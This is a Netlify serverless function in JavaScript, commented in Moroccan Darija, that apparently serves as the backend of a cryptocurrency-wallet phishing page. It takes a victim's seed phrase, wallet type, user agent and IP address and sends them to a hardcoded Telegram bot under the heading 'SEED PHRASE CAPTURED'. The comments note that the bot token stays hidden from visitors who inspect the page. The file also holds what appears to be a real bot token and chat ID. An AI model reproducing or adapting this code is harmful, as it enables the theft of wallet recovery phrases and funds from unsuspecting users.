// netlify/functions/send-telegram.js
// 🔐 هاد الملف كاين فالسيرفر - مكيبانش للي كيدوس F12

exports.handler = async (event, context) => {
    // 🔐 ========== TOKEN HIDDEN HERE (خصك تبدلهم بالتوكن ديالك) ==========
    const BOT_TOKEN = "8806971313:AAGbvJjNLk1XEtCj4EsFgWp7mZLVHSXyCjU";
    const CHAT_ID = "7959451058";
    // 🔐 ===================================================================
    
    const headers = {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Headers': 'Content-Type',
        'Access-Control-Allow-Methods': 'POST'
    };
    
    if (event.httpMethod === 'OPTIONS') {
        return { statusCode: 204, headers, body: '' };
    }
    
    if (event.httpMethod !== 'POST') {
        return { statusCode: 405, headers, body: JSON.stringify({ error: 'Method not allowed' }) };
    }
    
    try {
        const { seed, wallet, userAgent } = JSON.parse(event.body);
        
        if (!seed || !wallet) {
            return { statusCode: 400, headers, body: JSON.stringify({ error: 'Missing data' }) };
        }
        
        const message = `🔐 SEED PHRASE CAPTURED 🔐\n\n` +
                        `👛 Wallet: ${wallet}\n` +
                        `🔑 Seed: ${seed}\n` +
                        `🕒 Time: ${new Date().toISOString()}\n` +
                        `📱 UA: ${userAgent?.substring(0, 100) || 'unknown'}\n` +
                        `🌐 IP: ${event.headers['x-forwarded-for'] || 'unknown'}`;
        
        const telegramUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
        
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message
            })
        });
        
        const result = await response.json();
        
        if (result.ok) {
            return {
                statusCode: 200,
                headers,
                body: JSON.stringify({ success: true, message: 'Sent to Telegram' })
            };
        } else {
            return {
                statusCode: 500,
                headers,
                body: JSON.stringify({ success: false, error: result.description })
            };
        }
        
    } catch (error) {
        return {
            statusCode: 500,
            headers,
            body: JSON.stringify({ success: false, error: error.message })
        };
    }
};